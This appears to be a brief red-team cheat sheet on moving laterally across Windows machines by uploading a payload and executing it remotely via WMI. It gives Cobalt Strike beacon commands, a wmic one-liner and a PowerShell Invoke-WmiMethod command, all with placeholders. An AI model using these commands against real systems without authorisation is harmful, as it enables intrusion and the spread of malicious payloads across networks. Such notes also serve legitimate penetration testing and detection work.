Upload payload to the target, then execute it using WMI

# Via CS

```
cd <remote directory>
upload <payload>
remote-exec wmi <target> <payload>
link <target> 
```

# Via wmic

```
wmic /node:<target> process call create "cmd.exe /c <command>"
```

# Via PowerShell

```
Invoke-WmiMethod -Computer <target> -Class Win32_Process -Name create -Argument "<command>"
```